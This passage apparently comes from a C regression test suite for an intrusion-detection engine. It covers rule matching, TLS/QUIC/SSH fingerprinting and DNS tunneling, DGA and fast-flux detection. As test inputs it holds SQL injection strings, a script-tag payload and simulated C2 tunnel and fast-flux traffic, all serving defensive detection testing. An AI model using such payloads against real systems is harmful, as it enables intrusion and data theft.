    uint8_t bin_ok[] = { 0xaa, 0xbb, 0x00, 0x04, 'X', 'X', 'X', 'X', 'E', 'N', 'D' };
    /* 0x0004 <= 256 -> fails byte_test */
    pv.payload = bin_ok; pv.payload_len = (int)sizeof(bin_ok);
    assert(wardensig_ext_rule_match(3, &pv) == 0);
    /* Make value 0x0101 (257) with 257 padding bytes -> matches! */
    uint8_t bin_big[300];
    bin_big[0] = 0xaa; bin_big[1] = 0xbb; bin_big[2] = 0x01; bin_big[3] = 0x01;
    memset(bin_big + 4, 'A', 257);
    bin_big[261] = 'E'; bin_big[262] = 'N'; bin_big[263] = 'D';
    pv.payload = bin_big; pv.payload_len = 264;
    assert(wardensig_ext_rule_match(3, &pv) == 1);

    /* HTTP stat_code + bsize:3 */
    const char *resp418 = "HTTP/1.1 418 I'm a teapot\r\nContent-Length: 0\r\n\r\n";
    pv.is_request = 0;
    pv.payload = (const uint8_t *)resp418; pv.payload_len = (int)strlen(resp418);
    assert(wardensig_ext_rule_match(4, &pv) == 1);

    /* Per-SID enable/disable, severity override, list, and dry-run */
    assert(wardensig_ext_rule_set_enabled(910005, 0) == 0);
    assert(wardensig_ext_rule_match(4, &pv) == 0); /* disabled! */
    assert(wardensig_ext_rule_set_enabled(910005, 1) == 0);
    assert(wardensig_ext_rule_set_severity(910005, "CRITICAL") == 0);
    WsRuleSummary rows[8];
    int total = 0;
    int got = wardensig_ext_rule_list(rows, 8, 0, "910005", &total);
    assert(got == 1 && total == 1 && rows[0].sid == 910005 &&
           strcmp(rows[0].sev, "CRITICAL") == 0 && rows[0].hits >= 1);

    int dm = 0; char derr[128] = {0};
    assert(wardensig_ext_rule_test_dryrun(
        "alert tcp any any -> any 80 (msg:\"Dry\"; content:\"TESTME\"; sid:1;)",
        (const uint8_t *)"GET /TESTME HTTP/1.1", 20, 50000, 80, 6, &dm, derr, sizeof(derr)) == 0);
    assert(dm == 1);

    /* Port 443 cleartext SQLi MUST be detected (no blind TLS port skip!) */
    ids_clear_alerts();
    const uint8_t smac[6] = { 0x02, 0x61, 0x62, 0x63, 0x64, 0x65 };
    const uint8_t dmac[6] = { 0x02, 0x71, 0x72, 0x73, 0x74, 0x75 };
    const char *p443 = "GET /x?id=1 UNION SELECT 1 HTTP/1.1\r\nHost: x\r\n\r\n";
    uint8_t ip4[256], eth[300];
    int l = build_ipv4_tcp(ip4, sizeof(ip4), "198.51.100.40", "192.168.10.40",
                           53000, 443, 100, 0x18, (const uint8_t *)p443, (int)strlen(p443));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(has_alert("SQL"));

    /* High-port HTTP server response (src_port=8080 -> dst_port=53001) must NOT trigger XSS FP */
    ids_clear_alerts();
    const char *http_resp = "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<script>console.log(1)</script>";
    l = build_ipv4_tcp(ip4, sizeof(ip4), "192.168.10.41", "198.51.100.41",
                       8080, 53001, 200, 0x18, (const uint8_t *)http_resp, (int)strlen(http_resp));
    feed_dlt(DLT_EN10MB, eth, build_eth_frame(eth, sizeof(eth), smac, dmac, 0x0800, ip4, l));
    assert(!has_alert("XSS"));

    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  6. JA4+ Family, QUIC v2 + Multi-Packet ML-KEM, TLS Decrypt Bridge
 * ================================================================== */
#ifdef HAVE_OPENSSL
static void test_hkdf_expand_label(const unsigned char *secret, const char *label,
                                   unsigned char *out, int out_len) {
    unsigned char info[64];
    int p = 0;
    info[p++] = (unsigned char)(out_len >> 8);
    info[p++] = (unsigned char)(out_len & 0xFF);
    int ll = (int)strlen(label);
    info[p++] = (unsigned char)(6 + ll);
    memcpy(info + p, "tls13 ", 6); p += 6;
    memcpy(info + p, label, (size_t)ll); p += ll;
    info[p++] = 0x00;
    unsigned char buf[128];
    memcpy(buf, info, (size_t)p);
    buf[p++] = 0x01;
    unsigned char t[32];
    unsigned int tl = 0;
    HMAC(EVP_sha256(), secret, 32, buf, p, t, &tl);
    memcpy(out, t, (size_t)out_len);
}

static int build_quic_v2_initial(uint8_t *out, int cap, const uint8_t *dcid, int dcid_len,
                                 uint32_t pn, uint32_t crypto_off,
                                 const uint8_t *crypto_data, int crypto_len) {
    /* RFC 9369 v2 Initial salt */
    static const unsigned char V2_SALT[20] = {
        0x0d, 0xed, 0xe3, 0xde, 0xf7, 0x00, 0xa6, 0xdb, 0x81, 0x93,
        0x81, 0xbe, 0x6e, 0x26, 0x9d, 0xcb, 0xf9, 0xbd, 0x2e, 0xd9
    };
    unsigned char prk[32], csec[32], key[16], iv[12], hp[16];
    unsigned int prk_l = 0;
    HMAC(EVP_sha256(), V2_SALT, 20, dcid, dcid_len, prk, &prk_l);
    test_hkdf_expand_label(prk, "client in", csec, 32);
    test_hkdf_expand_label(csec, "quicv2 key", key, 16);
    test_hkdf_expand_label(csec, "quicv2 iv",  iv,  12);
    test_hkdf_expand_label(csec, "quicv2 hp",  hp,  16);

    /* Plaintext: CRYPTO frame (0x06) + varint off + varint len + data + PADDING to >= 32B */
    uint8_t pt[1024];
    int ptl = 0;
    pt[ptl++] = 0x06;
    if (crypto_off < 64) { pt[ptl++] = (uint8_t)crypto_off; }
    else { pt[ptl++] = (uint8_t)(0x40 | (crypto_off >> 8)); pt[ptl++] = (uint8_t)(crypto_off & 0xFF); }
    if (crypto_len < 64) { pt[ptl++] = (uint8_t)crypto_len; }
    else { pt[ptl++] = (uint8_t)(0x40 | (crypto_len >> 8)); pt[ptl++] = (uint8_t)(crypto_len & 0xFF); }
    memcpy(pt + ptl, crypto_data, (size_t)crypto_len); ptl += crypto_len;
    while (ptl < 32) pt[ptl++] = 0x00;

    /* Header: Long(0x80) | Fixed(0x40) | v2 Initial(0x10) | pnlen=2B(0x01) = 0xD1 */
    int h = 0;
    out[h++] = 0xD1;
    out[h++] = 0x6b; out[h++] = 0x33; out[h++] = 0x43; out[h++] = 0xcf; /* QUIC v2 */
    out[h++] = (uint8_t)dcid_len;
    memcpy(out + h, dcid, (size_t)dcid_len); h += dcid_len;
    out[h++] = 0; /* scid_len */
    out[h++] = 0; /* token_len */
    int plen = 2 + ptl + 16; /* 2B pn + ct + 16B tag */
    out[h++] = (uint8_t)(0x40 | (plen >> 8));
    out[h++] = (uint8_t)(plen & 0xFF);
    int pn_off = h;
    out[h++] = (uint8_t)(pn >> 8);
    out[h++] = (uint8_t)(pn & 0xFF);
    int aad_len = h;
    assert(aad_len + ptl + 16 <= cap);

    unsigned char nonce[12];
    memcpy(nonce, iv, 12);
    nonce[10] ^= (unsigned char)((pn >> 8) & 0xFF);
    nonce[11] ^= (unsigned char)(pn & 0xFF);

    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int outl = 0, fl = 0;
    EVP_EncryptInit_ex(ctx, EVP_aes_128_gcm(), NULL, NULL, NULL);
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, 12, NULL);
    EVP_EncryptInit_ex(ctx, NULL, NULL, key, nonce);
    EVP_EncryptUpdate(ctx, NULL, &outl, out, aad_len);
    EVP_EncryptUpdate(ctx, out + aad_len, &outl, pt, ptl);
    EVP_EncryptFinal_ex(ctx, out + aad_len + outl, &fl);
    EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_GET_TAG, 16, out + aad_len + ptl);
    EVP_CIPHER_CTX_free(ctx);

    /* Apply header protection */
    unsigned char mask[16];
    ctx = EVP_CIPHER_CTX_new();
    EVP_EncryptInit_ex(ctx, EVP_aes_128_ecb(), NULL, hp, NULL);
    EVP_CIPHER_CTX_set_padding(ctx, 0);
    EVP_EncryptUpdate(ctx, mask, &outl, out + pn_off + 4, 16);
    EVP_CIPHER_CTX_free(ctx);

    out[0] ^= (mask[0] & 0x0f);
    out[pn_off] ^= mask[1];
    out[pn_off + 1] ^= mask[2];
    return aad_len + ptl + 16;
}
#endif

static void test_ja4_plus_quic_v2_and_tls_bridge(void) {
    printf("[6/7] Testing JA4+ (JA4S/JA4H/JA4X/HASSH/JA4SSH), QUIC v2 ML-KEM, & TLS decrypt bridge...\n");

    /* 6a. JA4S from TLS 1.3 ServerHello */
    uint8_t sh[96];
    memset(sh, 0, sizeof(sh));
    sh[0] = 0x16; sh[1] = 0x03; sh[2] = 0x03; sh[3] = 0; sh[4] = 56;
    sh[5] = 0x02; sh[6] = 0; sh[7] = 0; sh[8] = 52;
    sh[9] = 0x03; sh[10] = 0x03; /* legacy ver */
    /* 32B random @ 11..42, sid_len=0 @ 43 */
    sh[44] = 0x13; sh[45] = 0x01; /* TLS_AES_128_GCM_SHA256 */
    sh[46] = 0x00; /* compression */
    sh[47] = 0x00; sh[48] = 0x06; /* ext_total = 6 */
    sh[49] = 0x00; sh[50] = 0x2b; sh[51] = 0x00; sh[52] = 0x02; sh[53] = 0x03; sh[54] = 0x04; /* supported_versions=1.3 */
    char ja3s[64] = {0}, ja4s[64] = {0};
    assert(wardensig_tls_serverhello_ex(sh, 61, 0, ja3s, sizeof(ja3s), ja4s, sizeof(ja4s)) == 1);
    assert(strlen(ja3s) == 32);
    assert(strncmp(ja4s, "t130100_1301_", 13) == 0);

    /* 6b. JA4H from HTTP request */
    const char *http_req =
        "GET /index.html HTTP/1.1\r\n"
        "Host: example.com\r\n"
        "Accept-Language: en-US,en;q=0.9\r\n"
        "User-Agent: Mozilla/5.0\r\n"
        "Referer: https://google.com/\r\n"
        "Cookie: b=2; a=1\r\n\r\n";
    char ja4h[64] = {0};
    assert(wardensig_http_ja4h((const uint8_t *)http_req, (int)strlen(http_req), ja4h, sizeof(ja4h)) == 1);
    assert(strncmp(ja4h, "ge11cr03enus_", 13) == 0);

    /* 6c. JA4X from minimal DER X.509 certificate */
    uint8_t der[] = {
        0x30, 0x39, /* Certificate (57 bytes) */
          0x30, 0x37, /* TBSCertificate (55 bytes) */
            0x02, 0x01, 0x01, /* serialNumber */
            0x30, 0x03, 0x06, 0x01, 0x01, /* sigAlg */
            0x30, 0x0e, /* issuer: CN="TestCA" */
              0x31, 0x0c, 0x30, 0x0a, 0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, 0x03, 'C', 'A', '1',
            0x30, 0x02, 0x05, 0x00, /* validity placeholder */
            0x30, 0x10, /* subject: CN="evil1" */
              0x31, 0x0e, 0x30, 0x0c, 0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, 0x05, 'e', 'v', 'i', 'l', '1',
            0xa3, 0x07, 0x30, 0x05, 0x06, 0x03, 0x55, 0x1d, 0x11 /* [3] ext OID */
    };
    char ja4x[48] = {0}, subj[64] = {0}, iss[64] = {0}, fp[72] = {0};
    assert(wardensig_tls_cert_ja4x(der, (int)sizeof(der), ja4x, sizeof(ja4x),
                                   subj, sizeof(subj), iss, sizeof(iss), fp, sizeof(fp)) == 1);
    assert(strcmp(subj, "evil1") == 0);
    assert(strcmp(iss, "CA1") == 0);
    assert(strlen(fp) == 64);
    assert(strlen(ja4x) == 38 && ja4x[12] == '_' && ja4x[25] == '_');

    /* 6d. SSH HASSH from RFC 4253 SSH_MSG_KEXINIT */
    uint8_t kex[256];
    int kp = 0;
    kex[kp++] = 0; kex[kp++] = 0; kex[kp++] = 0; kex[kp++] = 90; /* pkt_len */
    kex[kp++] = 4;  /* pad_len */
    kex[kp++] = 20; /* SSH_MSG_KEXINIT */
    memset(kex + kp, 0x11, 16); kp += 16; /* cookie */
    const char *nls[8] = {
        "curve25519-sha256", "ssh-ed25519", "aes128-gcm", "aes128-gcm",
        "hmac-sha2-256", "hmac-sha2-256", "none", "none"
    };
    for (int i = 0; i < 8; i++) {
        uint32_t nl = (uint32_t)strlen(nls[i]);
        kex[kp++] = 0; kex[kp++] = 0; kex[kp++] = 0; kex[kp++] = (uint8_t)nl;
        memcpy(kex + kp, nls[i], nl); kp += (int)nl;
    }
    char hassh[40] = {0};
    assert(wardensig_ssh_hassh(kex, kp, 0, hassh, sizeof(hassh)) == 1);
    assert(strlen(hassh) == 32);
    const char *bname = NULL;
    assert(wardensig_hassh_known_bad("b12d2871a1189eff20364cf5333619ee", &bname) == 1);

    /* 6e. JA4SSH behavioral reverse-tunnel detection */
    wardensig_ja4ssh_reset();
    char j4ssh[64] = {0}, jrole[48] = {0};
    int emitted = 0;
    for (int i = 0; i < 200; i++) {
        /* The server types (76 bytes), the client echoes (76 bytes) -> Reverse Shell / Tunnel */
        int c2s = (i % 3 != 1);
        int ack = (i % 3 == 0);
        int plen = ack ? 0 : 76;      /* one key and its echo, as OpenSSH sends them */
        if (wardensig_ja4ssh_observe(ip4_host("10.0.0.5"), ip4_host("198.51.100.5"),
                                     54000, 22, c2s, plen, ack,
                                     j4ssh, sizeof(j4ssh), jrole, sizeof(jrole))) {
            emitted = 1;
        }
    }
    assert(emitted == 1 && strstr(jrole, "Reverse") != NULL);

    /* 6f. QUIC v2 + Multi-Packet ML-KEM ClientHello Reassembly -> SNI + QUIC JA4 */
#ifdef HAVE_OPENSSL
    quic_sni_reset();
    uint8_t ch[256];
    int cp = 0;
    ch[cp++] = 0x01; ch[cp++] = 0; ch[cp++] = 0; ch[cp++] = 0; /* patch len */
    ch[cp++] = 0x03; ch[cp++] = 0x03;
    memset(ch + cp, 0x22, 32); cp += 32;
    ch[cp++] = 0; /* sid */
    ch[cp++] = 0; ch[cp++] = 2; ch[cp++] = 0x13; ch[cp++] = 0x01; /* cipher */
    ch[cp++] = 1; ch[cp++] = 0; /* comp */
    int ext_len_pos = cp; cp += 2;
    /* SNI extension: mlkem-test.example */
    const char *host = "mlkem-test.example";
    int hl = (int)strlen(host);
    ch[cp++] = 0x00; ch[cp++] = 0x00;
    ch[cp++] = 0x00; ch[cp++] = (uint8_t)(hl + 5);
    ch[cp++] = 0x00; ch[cp++] = (uint8_t)(hl + 3);
    ch[cp++] = 0x00;
    ch[cp++] = 0x00; ch[cp++] = (uint8_t)hl;
    memcpy(ch + cp, host, (size_t)hl); cp += hl;
    /* supported_versions = 1.3 */
    ch[cp++] = 0x00; ch[cp++] = 0x2b; ch[cp++] = 0x00; ch[cp++] = 0x03;
    ch[cp++] = 0x02; ch[cp++] = 0x03; ch[cp++] = 0x04;
    /* ALPN = h3 */
    ch[cp++] = 0x00; ch[cp++] = 0x10; ch[cp++] = 0x00; ch[cp++] = 0x05;
    ch[cp++] = 0x00; ch[cp++] = 0x03; ch[cp++] = 0x02; ch[cp++] = 'h'; ch[cp++] = '3';
    int ext_tot = cp - ext_len_pos - 2;
    ch[ext_len_pos] = (uint8_t)(ext_tot >> 8);
    ch[ext_len_pos + 1] = (uint8_t)(ext_tot & 0xFF);
    int ch_body = cp - 4;
    ch[2] = (uint8_t)(ch_body >> 8); ch[3] = (uint8_t)(ch_body & 0xFF);

    const uint8_t dcid[8] = { 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88 };
    uint8_t qp1[512], qp2[512];
    int split = 48; /* split right across extensions (before SNI completes!) */
    int q1l = build_quic_v2_initial(qp1, sizeof(qp1), dcid, 8, 1, 0, ch, split);
    int q2l = build_quic_v2_initial(qp2, sizeof(qp2), dcid, 8, 2, (uint32_t)split, ch + split, cp - split);
    char qsni[128] = {0}, qja4[64] = {0};
    assert(quic_initial_inspect(qp1, q1l, qsni, sizeof(qsni), qja4, sizeof(qja4)) == 0);
    assert(quic_initial_inspect(qp2, q2l, qsni, sizeof(qsni), qja4, sizeof(qja4)) == 1);
    assert(strcmp(qsni, "mlkem-test.example") == 0);
    assert(strncmp(qja4, "q13d0103h3_", 11) == 0);
#endif

    /* 6g. TLS Decryption -> WARDEN bridge */
    ids_init();
    ids_scope_set_allow_all(1);
    ids_clear_alerts();
    const char *dec_http = "POST /api HTTP/1.1\r\nHost: bank.local\r\n\r\nq=1 UNION SELECT * FROM accounts";
    ids_process_decrypted_payload("198.51.100.60", "192.168.10.60", 54321, 443, 1,
                                  (const uint8_t *)dec_http, (int)strlen(dec_http));
    const char *dec_ok = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
    ids_process_decrypted_payload("192.168.10.60", "198.51.100.60", 443, 54321, 0,
                                  (const uint8_t *)dec_ok, (int)strlen(dec_ok));
    assert(has_alert("SQL"));
    ids_cleanup();
    printf("    OK\n");
}

/* ==================================================================
 *  7. Deep DNS (0xC0 Compression, Tunnel FP/TP, NXDOMAIN DGA, Fast-Flux)
 * ================================================================== */
static int build_dns_udp_eth(uint8_t *eth, int cap, const char *sip, const char *dip,
                             uint16_t sp, uint16_t dp, int is_resp, uint8_t rcode,
                             const char *qname, uint32_t ans_ip_host, uint32_t ttl) {
    const uint8_t smac[6] = { 0x02, 0x81, 0x82, 0x83, 0x84, 0x85 };
    const uint8_t dmac[6] = { 0x02, 0x91, 0x92, 0x93, 0x94, 0x95 };
    uint8_t dns[320];
    memset(dns, 0, sizeof(dns));
    dns[0] = 0xAB; dns[1] = 0xCD;
    dns[2] = is_resp ? 0x81 : 0x01;
    dns[3] = (uint8_t)((is_resp ? 0x80 : 0x00) | (rcode & 0x0F));
    dns[5] = 1; /* qdcount = 1 */
    dns[7] = (is_resp && ans_ip_host) ? 1 : 0; /* ancount */
    int p = 12;
    const char *s = qname;
    while (*s) {
        const char *dot = strchr(s, '.');
        int ll = dot ? (int)(dot - s) : (int)strlen(s);
        dns[p++] = (uint8_t)ll;
        memcpy(dns + p, s, (size_t)ll); p += ll;
        if (!dot) break;
        s = dot + 1;
    }
    dns[p++] = 0;
    dns[p++] = 0; dns[p++] = 1; /* QTYPE A */
    dns[p++] = 0; dns[p++] = 1; /* QCLASS IN */
    if (is_resp && ans_ip_host) {
        /* Use RFC 1035 0xC0 0x0C compression pointer to qname at offset 12! */
        dns[p++] = 0xC0; dns[p++] = 0x0C;
        dns[p++] = 0; dns[p++] = 1; /* TYPE A */
        dns[p++] = 0; dns[p++] = 1; /* CLASS IN */
        dns[p++] = (uint8_t)(ttl >> 24); dns[p++] = (uint8_t)(ttl >> 16);
        dns[p++] = (uint8_t)(ttl >> 8);  dns[p++] = (uint8_t)(ttl & 0xFF);
        dns[p++] = 0; dns[p++] = 4; /* RDLEN 4 */
        dns[p++] = (uint8_t)(ans_ip_host >> 24); dns[p++] = (uint8_t)(ans_ip_host >> 16);
        dns[p++] = (uint8_t)(ans_ip_host >> 8);  dns[p++] = (uint8_t)(ans_ip_host & 0xFF);
    }

    uint8_t ip4[380];
    int tot = 20 + 8 + p;
    memset(ip4, 0, 28);
    ip4[0] = 0x45; ip4[2] = (uint8_t)(tot >> 8); ip4[3] = (uint8_t)(tot & 0xFF);
    ip4[8] = 64; ip4[9] = 17;
    struct in_addr sa, da;
    inet_pton(AF_INET, sip, &sa); inet_pton(AF_INET, dip, &da);
    memcpy(ip4 + 12, &sa.s_addr, 4); memcpy(ip4 + 16, &da.s_addr, 4);
    ip4[20] = (uint8_t)(sp >> 8); ip4[21] = (uint8_t)(sp & 0xFF);
    ip4[22] = (uint8_t)(dp >> 8); ip4[23] = (uint8_t)(dp & 0xFF);
    int ul = 8 + p;
    ip4[24] = (uint8_t)(ul >> 8); ip4[25] = (uint8_t)(ul & 0xFF);
    memcpy(ip4 + 28, dns, (size_t)p);
    return build_eth_frame(eth, cap, smac, dmac, 0x0800, ip4, tot);
}

static void test_deep_dns(void) {
    printf("[7/7] Testing deep DNS (0xC0 pointers, Shannon tunnel FP/TP, NXDOMAIN DGA, Fast-Flux)...\n");
    telemetry_init();
    telemetry_clear();
    ids_init();
    ids_scope_set_allow_all(1);
    uint8_t eth[420];

    /* 7a. DNS Response with 0xC0 compression pointer -> answers & TTL decoded into telemetry */
    int l = build_dns_udp_eth(eth, sizeof(eth), "8.8.8.8", "192.168.10.70", 53, 55000,
                              1, 0, "api.normal-site.org", ip4_host("93.184.216.34"), 120);
    feed_dlt(DLT_EN10MB, eth, l);
    TelDnsEntry td[4];
    int tn = telemetry_get_dns("api.normal-site.org", td, 4);
    assert(tn >= 1 && strcmp(td[0].answers, "93.184.216.34") == 0 && td[0].min_ttl == 120);

    /* 7b. Single-packet normal subdomain with digits -> must NOT false-positive DNS Tunneling */
    ids_clear_alerts();
    l = build_dns_udp_eth(eth, sizeof(eth), "192.168.10.71", "8.8.8.8", 55001, 53,
                          0, 0, "app1234567890.vercel.app", 0, 0);
    feed_dlt(DLT_EN10MB, eth, l);
    sleep(1);
    l = build_dns_udp_eth(eth, sizeof(eth), "192.168.10.71", "8.8.8.8", 55002, 53,
                          0, 0, "www.example.org", 0, 0);
    feed_dlt(DLT_EN10MB, eth, l);
    assert(!has_alert("DNS Tunneling"));

    /* 7c. Twelve long random names of one domain -> DNS Tunneling. The same name twelve times is none. */
    for (int i = 0; i < 12; i++) {
        l = build_dns_udp_eth(eth, sizeof(eth), "192.168.10.75", "8.8.8.8", (uint16_t)(55400 + i), 53,
                              0, 0, "a9f3k2m8x4q7w1z6b5n0c8v2p4r9t3y7.cdn.example", 0, 0);
        feed_dlt(DLT_EN10MB, eth, l);
    }
    char tun_q[12][64];
    uint32_t rnd = 7;
    for (int i = 0; i < 12; i++) {
        char *c = tun_q[i];
        for (int k = 0; k < 32; k++) { rnd = rnd * 1103515245u + 12345u; *c++ = "abcdefghijklmnopqrstuvwxyz0123456789"[(rnd >> 16) % 36]; }
        snprintf(c, sizeof(tun_q[i]) - 32, ".c2tun.evil");
    }
    for (int i = 0; i < 12; i++) {
        l = build_dns_udp_eth(eth, sizeof(eth), "192.168.10.72", "8.8.8.8", (uint16_t)(55100 + i), 53,
                              0, 0, tun_q[i], 0, 0);
        feed_dlt(DLT_EN10MB, eth, l);
    }
    sleep(1);
    /* Trigger ids_flow_analysis tick */
    l = build_dns_udp_eth(eth, sizeof(eth), "192.168.10.72", "8.8.8.8", 55109, 53,
                          0, 0, "ping.c2tun.evil", 0, 0);
    feed_dlt(DLT_EN10MB, eth, l);
    assert(has_alert("DNS Tunneling"));
    IdsGuiAlert seen[64];
    for (int i = ids_get_alerts_snapshot(seen, 64) - 1; i >= 0; i--) assert(strcmp(seen[i].src_ip, "192.168.10.75") != 0);

    /* 7d. NXDOMAIN storm (16 NXDOMAIN responses, each for another domain) -> triggers Suspected DGA (NXDOMAIN Storm) */
    ids_clear_alerts();
    for (int i = 0; i < 16; i++) {
        char qn[64];
        snprintf(qn, sizeof(qn), "xk9q%c2m8z%c.biz", 'a' + i, 'a' + (i * 7) % 26);
        l = build_dns_udp_eth(eth, sizeof(eth), "8.8.8.8", "192.168.10.73", 53, (uint16_t)(55200 + i),
                              1, 3, qn, 0, 0);
        feed_dlt(DLT_EN10MB, eth, l);
    }
    assert(has_alert("NXDOMAIN Storm"));

    /* 7e. Fast-Flux C2: 14 addresses in 14 networks with TTL=60s for the same name */
    ids_clear_alerts();
    for (int i = 0; i < 14; i++) {
        char ip_s[32];
        snprintf(ip_s, sizeof(ip_s), "185.%d.7.%d", 20 + i, 10 + i);
        l = build_dns_udp_eth(eth, sizeof(eth), "8.8.8.8", "192.168.10.74", 53, (uint16_t)(55300 + i),
                              1, 0, "bot.fastflux-c2.xyz", ip4_host(ip_s), 60);
        feed_dlt(DLT_EN10MB, eth, l);
    }
    assert(has_alert("Fast-Flux C2"));

    ids_cleanup();
    telemetry_cleanup();
    printf("    OK\n");
}

int main(void) {
    char cdir[] = "/tmp/ashwire_faz1_cfg_XXXXXX";
    assert(mkdtemp(cdir) != NULL);
    setenv("ASHWIRE_CONFIG_DIR", cdir, 1);
    printf("=== Ashwire Faz 1 WARDEN v4 Regression Suite ===\n");
    test_dlt_tunnels_and_padding();
    test_ip_defrag_and_overlap();
    test_live_tcp_stream();
    test_ipv6_and_flight_rec();
    test_suricata7_and_rule_manager();
    test_ja4_plus_quic_v2_and_tls_bridge();
    test_deep_dns();
    char ovr_p[512];
    snprintf(ovr_p, sizeof(ovr_p), "%s/warden_rule_overrides.conf", cdir);
    unlink(ovr_p);
    rmdir(cdir);
    unsetenv("ASHWIRE_CONFIG_DIR");
    printf("=== ALL 7 FAZ 1 WARDEN v4 TEST SUITES PASSED ===\n");
    return 0;
}
